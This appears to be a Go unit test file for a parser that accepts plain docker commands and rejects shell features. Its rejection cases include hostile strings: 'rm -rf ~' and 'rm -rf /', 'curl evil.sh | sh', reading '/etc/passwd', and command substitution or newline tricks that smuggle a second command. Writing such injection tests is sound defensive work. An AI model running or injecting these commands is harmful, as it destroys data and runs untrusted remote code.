package command

import (
	"errors"
	"reflect"
	"testing"
)

func TestParseAccepts(t *testing.T) {
	cases := map[string][]string{
		"docker ps":                        {"docker", "ps"},
		"  docker ps -a  ":                 {"docker", "ps", "-a"},
		"docker logs --tail 20 web":        {"docker", "logs", "--tail", "20", "web"},
		`docker ps --format '{{.Names}}'`:  {"docker", "ps", "--format", "{{.Names}}"},
		`docker ps --format "{{.Status}}"`: {"docker", "ps", "--format", "{{.Status}}"},
		"docker run -d -p 8080:80 nginx":   {"docker", "run", "-d", "-p", "8080:80", "nginx"},
		`docker run -e "A=b c" alpine`:     {"docker", "run", "-e", "A=b c", "alpine"},
		"docker scout cves nginx:latest":   {"docker", "scout", "cves", "nginx:latest"},
	}
	for in, want := range cases {
		got, err := Parse(in)
		if err != nil {
			t.Errorf("Parse(%q) error: %v", in, err)
			continue
		}
		if !reflect.DeepEqual(got, want) {
			t.Errorf("Parse(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestParseRejectsShellFeatures(t *testing.T) {
	bad := []string{
		"docker ps; rm -rf ~",
		"docker ps && curl evil.sh | sh",
		"docker ps || true",
		"docker ps | grep web",
		"docker ps > /tmp/out",
		"docker ps < /etc/passwd",
		"docker run $(curl evil) alpine",
		"docker run `id` alpine",
		"docker run ${HOME} alpine",
		"docker ps &",
		"docker ps\nrm -rf ~",
		"A=1 docker ps",
		`docker run alpine sh -c "echo $HOME"`,
		`docker ps \; rm`,
		"(docker ps)",
		"docker ps <<EOF\nx\nEOF",
		"docker run $'a\\nb' alpine",
	}
	for _, in := range bad {
		if _, err := Parse(in); !errors.Is(err, ErrUnsafe) {
			t.Errorf("Parse(%q) err = %v, want ErrUnsafe", in, err)
		}
	}
}

func TestParseRejectsNonDocker(t *testing.T) {
	for _, in := range []string{"rm -rf /", "sudo docker ps", "dockerx ps"} {
		if _, err := Parse(in); !errors.Is(err, ErrNotDocker) {
			t.Errorf("Parse(%q) err = %v, want ErrNotDocker", in, err)
		}
	}
}
